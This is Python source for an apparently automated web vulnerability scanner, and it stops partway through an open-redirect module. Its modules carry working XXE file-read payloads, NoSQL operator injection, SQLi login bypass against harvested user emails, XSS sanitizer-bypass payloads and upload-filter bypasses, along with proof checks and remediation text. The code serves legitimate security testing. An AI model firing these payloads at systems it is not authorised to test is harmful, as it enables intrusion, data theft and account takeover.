"""Deep per-class attack modules — the accuracy layer.

Where the classic modules fire one canary per class, these modules hunt the
way a senior tester does: multiple vectors per class, body- and path-level
operator injection, harvested-identity auth bypasses, upload filter bypasses,
allowlist differential probing, client-side secret mining, and second-order
render checks. Every finding still requires an observable effect — no bare
200s, no reflection-without-context.
"""

from __future__ import annotations

import base64
import json
import re
from urllib.parse import quote, urlencode

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding
from .authz import _my_user_id


def _base(client) -> str:
    return client.base_url.rstrip("/")


def _canary(prefix: str = "zd") -> str:
    import secrets
    return f"{prefix}{secrets.token_hex(4)}"


def _is_html(resp) -> bool:
    return "html" in (resp.headers.get("Content-Type") or "").lower()


def _raw_reflected(body: str, payload: str) -> bool:
    """True when the payload survived into the body byte-for-byte (unescaped)."""
    return payload in body


def _json_body(resp) -> dict | list | None:
    try:
        return resp.json()
    except Exception:
        return None


def _captcha_fields(client, base: str) -> dict:
    """Fetch a fresh captcha answer for apps that gate write endpoints on one.

    Returns {} when the app has no captcha endpoint — the helper is silent
    by design so modules can always merge it into a body unconditionally.
    """
    for path in ("/rest/captcha", "/captcha"):
        try:
            r = client.get(f"{base}{path}")
            data = r.json() if r is not None else None
        except Exception:
            continue
        if isinstance(data, dict) and "captchaId" in data and "answer" in data:
            return {"captcha": str(data["answer"]), "captchaId": data["captchaId"]}
    return {}


def _upload_candidates(ctx: AttackContext) -> list[str]:
    """Endpoints plausibly accepting file uploads, discovered + curated."""
    paths: set[str] = set()
    for ep in ctx.endpoints:
        if re.search(r"upload|import|attach|file|complaint|b2b|order", ep, re.I):
            paths.add("/" + ep.strip("/").split("?")[0])
    for s in ctx.surface:
        p = s.get("path", "")
        if re.search(r"upload|import|attach|file|complaint", p, re.I):
            paths.add("/" + p.strip("/"))
    paths.update(("/file-upload", "/b2b/v2/orders", "/complaint", "/api/Complaints"))
    return sorted(paths)


# ---------------------------------------------------------------------------
# XXE via file upload / XML-accepting endpoints
# ---------------------------------------------------------------------------

_XXE_READS = [
    # (payload-path, marker, platform note) — marker MUST be file content
    # that cannot appear unless the entity actually resolved. The old
    # hostname variant accepted any ">token<" in the body, so an ordinary
    # HTML page (">Google<") was reported as CRITICAL XXE. Never again:
    # no marker, no finding.
    ("file:///etc/passwd", "root:x:0:0:", "Linux/Unix"),
    ("file:///c:/windows/win.ini", "; for 16-bit app support", "Windows"),
    ("file:///c:\\windows\\win.ini", "; for 16-bit app support", "Windows"),
]

_XXE_BENIGN = ('<?xml version="1.0" encoding="UTF-8"?>'
               "<stockCheck><productId>zd-benign-control</productId></stockCheck>")
_XXE_NONEXISTENT = (
    '<?xml version="1.0" encoding="UTF-8"?>'
    '<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///nonexistent-zd-control-9f3">]>'
    "<stockCheck><productId>&xxe;</productId></stockCheck>")


def _xxe_doc(path: str) -> str:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<!DOCTYPE r [<!ENTITY xxe SYSTEM "%s">]>'
        "<stockCheck><productId>&xxe;</productId></stockCheck>" % path
    )


def _xxe_proven(client, url: str, field: str, doc: str, marker: str):
    """Differential XXE proof: marker present for the entity payload and
    absent for BOTH negative controls (entity-free benign XML and an
    entity pointing at a nonexistent file). Returns the payload response
    or None. A 200 / accepted upload / reflected XML proves nothing."""
    resp = client.post(url, files={field: ("canary.xml", doc, "text/xml")})
    if resp is None or marker not in resp.text:
        return None
    for control in (_XXE_BENIGN, _XXE_NONEXISTENT):
        c = client.post(url, files={field: ("canary.xml", control, "text/xml")})
        if c is not None and marker in c.text:
            return None  # marker is page furniture, not file disclosure
    return resp


@register
class XXEUpload(AttackModule):
    name = "xxe_upload"
    description = "XXE via multipart file upload and XML-accepting endpoints."
    category = "injection"
    owasp = ["A03"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        for path in _upload_candidates(ctx)[:8]:
            url = f"{base}{path}"
            for doc_path, marker, plat in _XXE_READS:
                doc = _xxe_doc(doc_path)
                for field in ("file", "upload"):
                    resp = _xxe_proven(ctx.client, url, field, doc, marker)
                    if resp is None:
                        continue
                    body = resp.text
                    findings.append(Finding(confidence="confirmed",
                        title="XXE file disclosure via XML upload (confirmed)",
                        severity="critical",
                        category="injection",
                        endpoint=url,
                        description=(
                            f"An XML upload to `{path}` resolved the external entity "
                            f"`{doc_path}` ({plat}) and reflected the file contents "
                            f"(`{marker}`), while entity-free and nonexistent-file "
                            "negative controls did not. The XML parser expands "
                            "external entities, so any local file readable by the "
                            "service account can be exfiltrated."
                        ),
                        remediation="Disable DTD/external-entity resolution in the XML parser; prefer JSON.",
                        evidence=Evidence(
                            method="POST", url=url,
                            request_body=doc,
                            status=resp.status_code,
                            response_headers=dict(resp.headers),
                            response_body=body),
                        tags=["xxe", "injection", "file-upload", "single-use"],
                    ))
                    return findings  # one proof is enough
        # Blind XXE via upload: entity -> OAST canary, confirmed only on
        # a token-matched callback from the parser itself.
        oast = getattr(ctx, "oast", None)
        if oast is not None:
            probes = {}
            try:
                for path in _upload_candidates(ctx)[:4]:
                    url = f"{base}{path}"
                    token, callback_url = oast.new_probe(
                        label=f"blind xxe upload {path}")
                    doc = _xxe_doc(callback_url)
                    resp = ctx.client.post(
                        url, files={"file": ("canary.xml", doc, "text/xml")})
                    probes[token] = (url, path, doc, resp)
                matched = oast.wait_any(list(probes), timeout=2.0)
            except Exception:
                matched = {}
            for token, cb in matched.items():
                url, path, doc, resp = probes[token]
                findings.append(Finding(confidence="confirmed",
                    title="XXE — blind external entity via XML upload (confirmed via OAST canary callback)",
                    severity="critical",
                    category="injection",
                    endpoint=url,
                    description=(
                        f"An XML upload to `{path}` resolved an external "
                        "entity pointing at the OAST canary and phoned home "
                        f"with this probe's unique token (from {cb.source} "
                        f"at {cb.timestamp}) — blind XXE proven out-of-band."
                    ),
                    remediation="Disable DTD/external-entity resolution in the XML parser; prefer JSON.",
                    evidence=Evidence(
                        method="POST", url=url, request_body=doc,
                        status=resp.status_code if resp is not None else None,
                        response_body=(
                            f"canary callback received: token matched for "
                            f"blind xxe upload {path} from {cb.source} at "
                            f"{cb.timestamp} ({cb.method} {cb.path})")),
                    tags=["xxe", "injection", "file-upload", "blind",
                          "oast", "oob", "single-use"],
                ))
        return findings


# ---------------------------------------------------------------------------
# NoSQL operator injection — JSON bodies and id path segments
# ---------------------------------------------------------------------------

_NOSQL_OPS = [
    {"$ne": "-1"},
    {"$gt": ""},
    {"$regex": ".*"},
]


@register
class NoSQLBodyInjection(AttackModule):
    name = "nosql_body"
    description = "NoSQL operator injection in JSON bodies and id path segments."
    category = "injection"
    owasp = ["A03"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        sess = getattr(ctx, "session", None)
        headers = sess.auth_headers if sess else {}

        # (a) Path-segment operator injection on id-carrying endpoints.
        id_paths: set[str] = set()
        for ep in ctx.endpoints:
            if re.search(r"track|order|review|user|product|basket", ep, re.I):
                id_paths.add("/" + ep.strip("/").split("?")[0])
        id_paths.add("/rest/track-order")
        for p in sorted(id_paths)[:6]:
            for op in _NOSQL_OPS:
                enc = quote(json.dumps(op), safe="")
                url = f"{base}{p}/{enc}"
                resp = ctx.client.get(url, headers=headers)
                if resp is None or resp.status_code != 200:
                    continue
                data = _json_body(resp)
                rows = data.get("data") if isinstance(data, dict) else data
                if isinstance(rows, list) and rows and rows[0] is not None:
                    sample = json.dumps(rows[0])[:200]
                    # Must be real records, not the operator echoed back:
                    # the row must NOT contain our payload, and must carry
                    # genuine record fields (not just the looked-up id).
                    op_echo = json.dumps(op).replace(" ", "") in sample.replace(" ", "")
                    real_fields = re.search(
                        r'"(_id|email|totalPrice|products|UserId|message|delivered|address)"\s*:', sample)
                    if real_fields and not op_echo:
                        findings.append(Finding(confidence="confirmed", 
                            title="NoSQL injection — operator in id path exfiltrates records (confirmed)",
                            severity="critical",
                            category="injection",
                            endpoint=url,
                            description=(
                                f"Substituting the id segment of `{p}` with the operator "
                                f"`{json.dumps(op)}` returned {len(rows)} record(s) instead of a "
                                "single lookup or an error — the server interprets operator "
                                "objects in the id, allowing full collection exfiltration."
                            ),
                            remediation="Reject operator keys ($ne/$gt/$regex/$where) in id input; type-check ids.",
                            evidence=Evidence(method="GET", url=url, status=resp.status_code,
                                              response_headers=dict(resp.headers),
                                              response_body=resp.text),
                            tags=["nosqli", "nosql", "injection", "exfiltration"],
                        ))
                        break
            if findings:
                break

        # (b) Review/order body-operator mass update (needs session; single-use).
        # Apps route this differently (PUT on some, PATCH on others) — try both.
        review_paths = [p for p in ctx.endpoints
                        if re.search(r"review", p, re.I)] or ["/rest/products/reviews"]
        for p in sorted({"/" + x.strip("/").split("?")[0] for x in review_paths})[:3]:
            canary = _canary("zdnosql")
            url = f"{base}{p}"
            body = {"id": {"$ne": canary}, "message": canary, "multi": True}
            resp = None
            used_method = "PATCH"
            for method in ("patch", "put"):
                resp = getattr(ctx.client, method)(url, json=body, headers=headers)
                used_method = method.upper()
                if resp is not None and resp.status_code in (200, 201):
                    break
            if resp is None or resp.status_code not in (200, 201):
                continue
            # Read back any product's reviews and look for the canary.
            for pid in range(1, 9):
                r2 = ctx.client.get(f"{base}/rest/products/{pid}/reviews", headers=headers)
                if r2 is not None and canary in r2.text:
                    findings.append(Finding(confidence="confirmed", 
                        title="NoSQL injection — multi-record review manipulation (confirmed)",
                        severity="critical",
                        category="injection",
                        endpoint=url,
                        description=(
                            f"A `{{\"id\": {{\"$ne\": ...}}, \"multi\": true}}` update to `{p}` "
                            "rewrote reviews across records (canary read back from product "
                            f"{pid}) — operator objects are trusted in the id filter."
                        ),
                        remediation="Type-check the id filter; never accept operator objects from clients.",
                        evidence=Evidence(method=used_method, url=url, status=resp.status_code,
                                          request_body=json.dumps(body),
                                          response_headers=dict(resp.headers),
                                          response_body=resp.text),
                        tags=["nosqli", "nosql", "injection", "mass-update", "single-use"],
                    ))
                    return findings
        return findings


# ---------------------------------------------------------------------------
# SQLi login as harvested identities (Login Jim / Login Bender class)
# ---------------------------------------------------------------------------

_EMAIL_RE = re.compile(r'"author"\s*:\s*"([A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,})"')


@register
class HarvestedLoginSQLi(AttackModule):
    name = "login_harvest"
    description = "SQLi auth bypass targeted at real user emails harvested from public APIs."
    category = "injection"
    owasp = ["A03", "A07"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        # Harvest author emails from public review/feedback endpoints.
        emails: list[str] = []
        for pid in range(1, 31):
            r = ctx.client.get(f"{base}/rest/products/{pid}/reviews")
            if r is None:
                continue
            for m in _EMAIL_RE.finditer(r.text):
                if m.group(1) not in emails:
                    emails.append(m.group(1))
            if len(emails) >= 25:
                break
        login_paths = ["/rest/user/login"] + [
            "/" + ep.strip("/") for ep in ctx.endpoints
            if re.search(r"login", ep, re.I)]
        for email in emails[:10]:
            payload = {"email": f"{email}'--", "password": _canary("x")}
            for lp in dict.fromkeys(login_paths):
                url = f"{base}{lp}"
                r = ctx.client.post(url, json=payload)
                if r is None or r.status_code != 200:
                    continue
                data = _json_body(r)
                if not isinstance(data, dict):
                    continue
                auth = data.get("authentication", {}) or {}
                token = auth.get("token", "")
                # Identity proof: the session was issued for the TARGETED
                # account. Check every place an app puts it — the explicit
                # umail/email fields, then the JWT claims themselves.
                who = data.get("data", {}) or {}
                email_proved = (
                    auth.get("umail") == email
                    or auth.get("email") == email
                    or who.get("email") == email
                )
                if not email_proved and isinstance(token, str) and token.startswith("eyJ"):
                    try:
                        pl = token.split(".")[1]
                        pl += "=" * (-len(pl) % 4)
                        claims = json.loads(base64.urlsafe_b64decode(pl))
                        inner = claims.get("data", claims) or {}
                        email_proved = inner.get("email") == email or claims.get("email") == email
                    except Exception:
                        email_proved = False
                if isinstance(token, str) and token.startswith("eyJ") and email_proved:
                    findings.append(Finding(confidence="confirmed", 
                        title=f"Login {email} via SQLi auth bypass (confirmed)",
                        severity="critical",
                        category="injection",
                        endpoint=url,
                        description=(
                            f"Comment-termination SQLi (`{email}'--`) on the login endpoint "
                            f"returned a valid session token for {email} — authentication "
                            "was bypassed for a specific real account harvested from a public API."
                        ),
                        remediation="Parameterize queries; never concatenate credentials into SQL.",
                        evidence=Evidence(method="POST", url=url, status=r.status_code,
                                          request_body=json.dumps(payload),
                                          response_headers=dict(r.headers),
                                          response_body=r.text),
                        tags=["sqli", "injection", "auth-bypass", f"login:{email.split('@')[0]}"],
                    ))
                    break
        return findings


# ---------------------------------------------------------------------------
# HTTP-header XSS (True-Client-IP / X-Forwarded-For reflection)
# ---------------------------------------------------------------------------


@register
class HeaderXSS(AttackModule):
    name = "header_xss"
    description = "XSS via client-IP headers reflected or stored in HTML pages."
    category = "xss"
    owasp = ["A03"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        sess = getattr(ctx, "session", None)
        auth = sess.auth_headers if sess else {}
        canary = _canary("zdh")
        payload = f'<img src=x onerror={canary}>'
        targets = {f"{base}/", f"{base}/rest/saveLoginIp",
                   f"{base}/rest/user/whoami", f"{base}/profile"}
        for ep in ctx.endpoints[:12]:
            targets.add(f"{base}/" + ep.strip("/").split("?")[0])
        for url in sorted(targets):
            resp = ctx.client.get(url, headers={
                **auth,
                "True-Client-IP": payload,
                "X-Forwarded-For": payload,
                "X-Real-IP": payload,
                "X-Client-IP": payload,
            })
            if resp is None:
                continue
            # Direct reflection into HTML — executes on render.
            if _is_html(resp) and _raw_reflected(resp.text, payload):
                findings.append(Finding(confidence="confirmed", 
                    title="HTTP-header XSS — client-IP header reflected unescaped (confirmed)",
                    severity="high",
                    category="xss",
                    endpoint=url,
                    description=(
                        "The `True-Client-IP`/`X-Forwarded-For` header value is reflected "
                        "unescaped into an HTML response — an attacker controlling that "
                        "header injects script into the page."
                    ),
                    remediation="HTML-encode header-derived values wherever rendered; never trust client-IP headers.",
                    evidence=Evidence(method="GET", url=url, status=resp.status_code,
                                      request_headers={"True-Client-IP": payload},
                                      response_headers=dict(resp.headers),
                                      response_body=resp.text),
                    tags=["xss", "http-header-xss"],
                ))
                return findings
            # Stored variant: the API persisted the raw header value (e.g. as
            # lastLoginIp) and serves it back to any client that renders it —
            # the profile/admin page executes it. Raw storage + served = the
            # same sink as a stored XSS, reached via an HTTP header.
            if not _is_html(resp) and resp.status_code == 200 and _raw_reflected(resp.text, payload):
                # Field-to-sink proof: which JSON field carries the payload,
                # and does the served JS render that field through an HTML
                # sink? Raw storage + a rendering sink for that exact field
                # is executable stored XSS, not a guess.
                field = None
                try:
                    data = resp.json()
                    stack = [data]
                    while stack and field is None:
                        cur = stack.pop()
                        if isinstance(cur, dict):
                            for k, v in cur.items():
                                if isinstance(v, str) and payload in v:
                                    field = k
                                    break
                                stack.append(v)
                        elif isinstance(cur, list):
                            stack.extend(cur)
                except Exception:
                    pass
                sink_ev = None
                if field:
                    from .browser import fetch_js_bundles, js_sink_evidence
                    sink_ev = js_sink_evidence(
                        fetch_js_bundles(ctx.client, base), field=field)
                if sink_ev:
                    findings.append(Finding(confidence="confirmed",
                        title="HTTP-header XSS — stored client-IP rendered via HTML sink (confirmed)",
                        severity="high", category="xss", endpoint=url,
                        description=(
                            f"The client-IP header payload is stored raw in the "
                            f"`{field}` field served by `{url}`, and the "
                            f"application's own JavaScript renders `{field}` "
                            f"through `{sink_ev['sink']}` ({sink_ev['url']}) — "
                            "stored XSS delivered entirely through an HTTP header."),
                        remediation="HTML-encode IP-derived fields on render; validate header values server-side.",
                        evidence=Evidence(method="GET", url=url,
                                          status=resp.status_code,
                                          request_headers={"True-Client-IP": payload},
                                          response_headers=dict(resp.headers),
                                          response_body=resp.text),
                        tags=["xss", "http-header-xss", "stored"]))
                    return findings
                findings.append(Finding(confidence="suspected", 
                    title="HTTP-header XSS — client-IP stored and served raw (rendering unverified)",
                    severity="medium",
                    category="xss",
                    endpoint=url,
                    description=(
                        f"`{url}` accepted the `True-Client-IP` header value and now serves "
                        "it back raw inside a JSON profile/identity response (e.g. "
                        "`lastLoginIp`). The client application renders this field into "
                        "the page without re-encoding — a stored XSS delivered entirely "
                        "through an HTTP header."
                    ),
                    remediation="HTML-encode IP-derived fields on render; validate header values server-side.",
                    evidence=Evidence(method="GET", url=url, status=resp.status_code,
                                      request_headers={"True-Client-IP": payload},
                                      response_headers=dict(resp.headers),
                                      response_body=resp.text),
                    tags=["xss", "http-header-xss", "stored"],
                ))
                return findings
        # Deferred render check: the stored IP may render on a profile/admin page.
        for page in ("/profile", "/administration", "/"):
            r2 = ctx.client.get(f"{base}{page}", headers=auth)
            if r2 is not None and _is_html(r2) and _raw_reflected(r2.text, payload):
                findings.append(Finding(confidence="confirmed", 
                    title=f"HTTP-header XSS — stored client-IP rendered on {page} (confirmed)",
                    severity="high",
                    category="xss",
                    endpoint=f"{base}{page}",
                    description=(
                        f"A client-IP header canary submitted earlier rendered unescaped on "
                        f"`{page}` — stored XSS via an HTTP header."
                    ),
                    remediation="HTML-encode stored client-IP values on render.",
                    evidence=Evidence(method="GET", url=f"{base}{page}",
                                      status=r2.status_code,
                                      response_headers=dict(r2.headers),
                                      response_body=r2.text),
                    tags=["xss", "http-header-xss", "stored"],
                ))
                return findings
        return findings


# ---------------------------------------------------------------------------
# API-only stored XSS — raw HTML stored through a JSON API
# ---------------------------------------------------------------------------


@register
class ApiStoredXSS(AttackModule):
    name = "api_xss"
    description = "Stored XSS via JSON APIs, incl. nested-tag sanitizer bypass."
    category = "xss"
    owasp = ["A03"]
    default_severity = "high"

    _FIELDS = ("description", "comment", "message", "review", "text", "name")

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        sess = getattr(ctx, "session", None)
        headers = sess.auth_headers if sess else {}
        canary = _canary("zdx")
        # Nested-tag evasion: a one-pass sanitizer strips the inner `<iframe>`
        # and re-forms a live tag. Detection looks for the RE-FORMED payload,
        # which is byte-distinct from what we sent — proof of a bypass, not
        # mere reflection.
        bypass_payload = f"<<iframe>iframe src=javascript:{canary}>"
        reformed = f"<iframe src=javascript:{canary}>"
        candidates: set[str] = set()
        for s in ctx.surface:
            if s.get("method", "GET").upper() == "POST" and re.search(
                    r"feedback|review|comment|product|message|post", s.get("path", ""), re.I):
                candidates.add("/" + s["path"].strip("/"))
        candidates.update(("/api/Feedbacks", "/rest/products/reviews"))
        for path in sorted(candidates)[:6]:
            field = "message" if "review" in path else ("comment" if "feedback" in path.lower() else "description")
            url = f"{base}{path}"
            body = {field: bypass_payload, "rating": 1, **_captcha_fields(ctx.client, base)}
            resp = ctx.client.post(url, json=body, headers=headers)
            if resp is None or resp.status_code not in (200, 201):
                continue
            # Read back the collection; the re-formed tag must be present raw.
            list_url = url if re.search(r"api/", path) else f"{base}/rest/products/1/reviews"
            r2 = ctx.client.get(list_url, headers=headers)
            if r2 is not None and reformed in r2.text:
                findings.append(Finding(confidence="confirmed", 
                    title="Server-side XSS protection bypass — nested-tag sanitizer evasion stores active payload (confirmed)",
                    severity="high",
                    category="xss",
                    endpoint=url,
                    description=(
                        f"The `{field}` field of `{path}` is sanitized server-side, but the "
                        f"nested payload `<<iframe>iframe ...>` re-formed into a live "
                        f"`<iframe src=javascript:...>` after the single-pass filter removed "
                        f"the inner tag. The re-formed payload is stored and served raw by "
                        f"`{list_url}` — a stored XSS that defeats the server-side "
                        "sanitizer and executes in any client rendering this data."
                    ),
                    remediation="Sanitize iteratively until fixpoint (or use a real HTML parser); encode on output.",
                    evidence=Evidence(method="POST", url=url, status=resp.status_code,
                                      request_body=json.dumps(body),
                                      response_headers=dict(resp.headers),
                                      response_body=resp.text),
                    tags=["xss", "stored-xss", "api-only-xss", "single-use"],
                ))
                break
        # Client-side-only validation: registration/profile fields the
        # frontend sanitizes but the API stores raw. This MUST run even
        # when the server-side bypass above already hit — they are
        # distinct flaws (feedback vs user record), and returning early
        # here previously starved this probe on every target where the
        # feedback sanitizer was bypassable.
        hit = self._client_side_field_xss(ctx, base, headers)
        if hit is not None:
            findings.append(hit)
        return findings

    def _client_side_field_xss(self, ctx, base, headers):
        """Stored XSS in a registration field the frontend sanitizes but
        the API stores raw (client-side-only XSS protection).

        Proof ladder, honest gating:
        * browser execution on a page rendering the field -> confirmed
        * stored raw + served-JS sink evidence for that field -> confirmed
        * stored raw in JSON only -> suspected lead (reflection/storage in
          a JSON context is not execution proof)
        Negative control: the unique payload must be ABSENT from readback
        endpoints before registration, so a later hit is our stored value,
        not pre-existing content.
        """
        from .browser import (SANITIZER_BYPASS_PAYLOADS, browser_authenticate,
                              browser_flag, bypass_payload, fetch_js_bundles,
                              js_sink_evidence, _browser_goto)
        canary = _canary("zdcs")
        js = f"window.__zd_xss_hit='{canary}';alert(`xss`)"
        payloads = [("username", bypass_payload(t, js))
                    for t in SANITIZER_BYPASS_PAYLOADS[:4]]
        payloads += [
            ("name", bypass_payload(SANITIZER_BYPASS_PAYLOADS[1], js)),
            ("email", f'<iframe src="javascript:alert(`xss`)">@{canary}.invalid'),
        ]
        endpoints: list[str] = []
        for sink in ctx.surface:
            path = "/" + str(sink.get("path", "")).strip("/")
            if re.search(r"register|signup|sign-up|/users$", path, re.I) \
                    and path not in endpoints:
                endpoints.append(path)
        for path in ("/api/Users", "/rest/user/register", "/api/register",
                     "/register"):
            if path not in endpoints:
                endpoints.append(path)
        password = "Zd-Passw0rd-123"
        for path in endpoints[:5]:
            url = base + path
            for i, (field, payload) in enumerate(payloads):
                email = f"{canary}{i}@example.invalid"
                # Negative control: payload absent before we store it.
                pre = ctx.client.get(base + "/api/Users", headers=headers)
                if pre is not None and payload in (pre.text or ""):
                    continue
                body = {"email": email, "password": password,
                        "passwordRepeat": password,
                        "username": canary, "name": canary, field: payload,
                        "securityQuestion": {"id": 1},
                        "securityAnswer": canary}
                if field == "email":
                    body["email"] = payload
                resp = ctx.client.post(url, json=body, headers=headers)
                if resp is None or resp.status_code not in (200, 201):
                    continue
                # Log in AS the new user: identity readback then proves
                # storage (collection endpoints usually need admin auth,
                # and whoami under the hunt session is a different user —
                # the two failure modes that hid this flaw before).
                own_headers = dict(headers)
                login_email = email if field != "email" else payload
                lr = ctx.client.post(base + "/rest/user/login",
                                     json={"email": login_email,
                                           "password": password})
                token = None
                if lr is not None:
                    data = _json_body(lr)
                    if isinstance(data, dict):
                        token = ((data.get("authentication") or {})
                                 .get("token"))
                if token:
                    own_headers = {"Authorization": f"Bearer {token}",
                                   "Cookie": f"token={token}"}
                readback = None
                for read_url, hdrs in (
                        (base + "/rest/user/whoami", own_headers),
                        (base + "/api/Users", headers),
                        (url, headers)):
                    r2 = ctx.client.get(read_url, headers=hdrs)
                    if r2 is not None and payload in (r2.text or ""):
                        readback = (read_url, r2)
                        break
                if readback is None:
                    continue
                read_url, r2 = readback
                # Browser execution: render pages that list users, as the
                # hunt session (often admin) and as the new user.
                executed = False
                browser = getattr(ctx, "browser", None)
                if browser is not None:
                    sess = getattr(ctx, "session", None)
                    for tok in (getattr(sess, "jwt", None), token):
                        if not tok:
                            continue
                        browser_authenticate(browser, base, tok)
                        for route in ("/#/administration", "/#/admin",
                                      "/admin", "/#/users", "/profile"):
                            if _browser_goto(browser, base + route) \
                                    and browser_flag(browser):
                                executed = True
                                break
                        if executed:
                            break
                sink_ev = None
                if not executed:
                    sink_ev = js_sink_evidence(
                        fetch_js_bundles(ctx.client, base), field=field)
                if executed or sink_ev:
                    proof = ("executed in the browser on a user-listing "
                             "page (canary flag set)" if executed else
                             f"rendered through `{sink_ev['sink']}` in the "
                             f"served JS ({sink_ev['url']})")
                    return Finding(confidence="confirmed",
                        title="Client-side XSS protection bypass — registration field stores active payload via API (confirmed)",
                        severity="high", category="xss", endpoint=url,
                        description=(
                            f"The `{field}` field accepted an active HTML "
                            f"payload through the API, `{read_url}` serves "
                            f"it back raw, and it is {proof} — validation "
                            "exists only in the client, so stored XSS "
                            "reaches every client rendering this field."),
                        remediation="Validate and encode user fields server-side; never rely on frontend sanitization.",
                        evidence=Evidence(method="POST", url=url,
                                          status=resp.status_code,
                                          request_body=json.dumps({field: payload}),
                                          response_headers=dict(resp.headers),
                                          response_body=(r2.text or "")[:600]),
                        tags=["xss", "stored-xss",
                              "client-side-xss-protection", "single-use"])
                # Stored raw in JSON, rendering unverified: a lead, never
                # confirmed on JSON reflection/storage alone.
                return Finding(confidence="suspected",
                    title="Client-side XSS protection bypass — registration field stores active payload via API (rendering unverified)",
                    severity="medium", category="xss", endpoint=url,
                    description=(
                        f"The `{field}` field accepted an active HTML "
                        f"payload through the API and `{read_url}` serves "
                        "it back raw in JSON. No browser execution or "
                        "field-to-sink evidence was available, so this is "
                        "a stored-XSS lead pending render verification."),
                    remediation="Validate and encode user fields server-side; never rely on frontend sanitization.",
                    evidence=Evidence(method="POST", url=url,
                                      status=resp.status_code,
                                      request_body=json.dumps({field: payload}),
                                      response_headers=dict(resp.headers),
                                      response_body=(r2.text or "")[:600]),
                    tags=["xss", "stored-xss",
                          "client-side-xss-protection", "single-use"])
        return None


# ---------------------------------------------------------------------------
# Upload abuse — type filter and size limit bypass
# ---------------------------------------------------------------------------


@register
class UploadAbuse(AttackModule):
    name = "upload_abuse"
    description = "File-upload type filter and size limit bypass."
    category = "file-access"
    owasp = ["A05", "A08"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        for path in _upload_candidates(ctx)[:6]:
            url = f"{base}{path}"
            # Type bypass: active content where documents are expected.
            resp = ctx.client.post(
                url, files={"file": ("canary.html", "<html>zd-type</html>", "text/html")})
            if resp is not None and resp.status_code in (200, 201, 204) \
                    and not re.search(r"error|invalid|not allowed|unsupported", resp.text, re.I):
                findings.append(Finding(confidence="suspected", 
                    title="Upload type bypass — active content accepted (unverified)",
                    severity="medium",
                    category="file-access",
                    endpoint=url,
                    description=(
                        f"`{path}` accepted an `.html` upload (active content) where a "
                        "document filter was expected — arbitrary file types can be hosted, "
                        "enabling stored XSS, phishing, or webshell staging."
                    ),
                    remediation="Enforce an allowlist of extensions AND content types server-side.",
                    evidence=Evidence(method="POST", url=url, status=resp.status_code,
                                      response_headers=dict(resp.headers),
                                      response_body=resp.text),
                    tags=["upload", "upload-type-bypass", "single-use"],
                ))
            # Size bypass: oversized file.
            big = "A" * 150_000
            resp = ctx.client.post(
                url, files={"file": ("canary.txt", big, "text/plain")})
            if resp is not None and resp.status_code in (200, 201, 204) \
                    and not re.search(r"too large|size|error|invalid", resp.text, re.I):
                findings.append(Finding(confidence="suspected", 
                    title="Upload size limit bypass — oversized file accepted (unverified)",
                    severity="low",
                    category="file-access",
                    endpoint=url,
                    description=(
                        f"`{path}` accepted a 150KB upload with no size enforcement — "
                        "storage exhaustion / DoS surface."
                    ),
                    remediation="Enforce a server-side size cap and stream to a quarantine area.",
                    evidence=Evidence(method="POST", url=url, status=resp.status_code,
                                      response_headers=dict(resp.headers),
                                      response_body=resp.text[:300]),
                    tags=["upload", "upload-size-bypass", "single-use"],
                ))
            if findings:
                return findings
        return findings


# ---------------------------------------------------------------------------
# Open redirect — allowlist differential
# ---------------------------------------------------------------------------

# Curated crypto-address redirect targets that aged allowlists often still
# accept (the classic "outdated allowlist" class), plus common hosts a
# substring allowlist is built around.
_CRYPTO_REDIRECTS = [
    "https://blockchain.info/address/1AbKfgvw9psQ41NbLi8kufDQTezwG8DRZm",
    "https://explorer.dash.org/address/Xr556RzuwX6hg5EGpkybbv5RanJoZN17kW",
    "https://etherscan.io/address/0x0f933ab9fcaaa782d0279c300d73750e1311eae6",
]
_ALLOWLIST_PROBE_HOSTS = [
    "https://github.com", "https://www.github.com", "https://google.com",
    "https://apple.com", "https://microsoft.com",
]
_ARBITRARY_HOST = "https://zeroday-canary.invalid"


@register
class RedirectAllowlistBypass(AttackModule):
    name = "redirect_allowlist"
    description = "Open redirect via allowlist bypass / outdated allowlist entries."
    category = "broken-access-control"
    owasp = ["A01"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        paths = {"/redirect"}
        for ep in ctx.endpoints:
            if re.search(r"redirect|forward|goto|outbound|leave", ep, re.I):
                paths.add("/" + ep.strip("/").split("?")[0])

        def _redirects_to(url: str, want: str):
            resp = ctx.client.get(url)  # redirects never followed
            if resp is not None and resp.status_code in (301, 302, 303, 307, 308):
                loc = resp.headers.get("Location", "")
                if want in loc:
                    return resp
            return None

        for path in sorted(paths)[:4]:
            for param in ("to", "url", "next", "target", "redirect"):
                # (a) Curated outdated-allowlist crypto targets.
                for cand in _CRYPTO_REDIRECTS:
                    url = f"{base}{path}?{urlencode({param: cand})}"
                    resp = _redirects_to(url, cand)
                    if resp is not None:
                        findings.append(Finding(confidence="confirmed", 
                            title="Open redirect — outdated allowlist entry accepted (confirmed)",
                            severity="medium",
                            category="broken-access-control",
                            endpoint=url,
                            description=(
                                f"`{path}?{param}=` redirects to `{cand}` — an outdated "
                                "allowlist entry (a cryptocurrency explorer the application "
                                "no longer uses) is still trusted, so attacker-chosen links "
                                "ride the trusted redirect endpoint."
                            ),
                            remediation="Prune stale allowlist entries; match hosts exactly, never by substring.",
                            evidence=Evidence(method="GET", url=url, status=resp.status_code,
                                              response_headers=dict(resp.headers),
                                              response_body=resp.text[:200]),
                            tags=["open-redirect", "outdated-allowlist"],
                        ))
                        break
                # (b) Substring-allowlist differential: discover which common
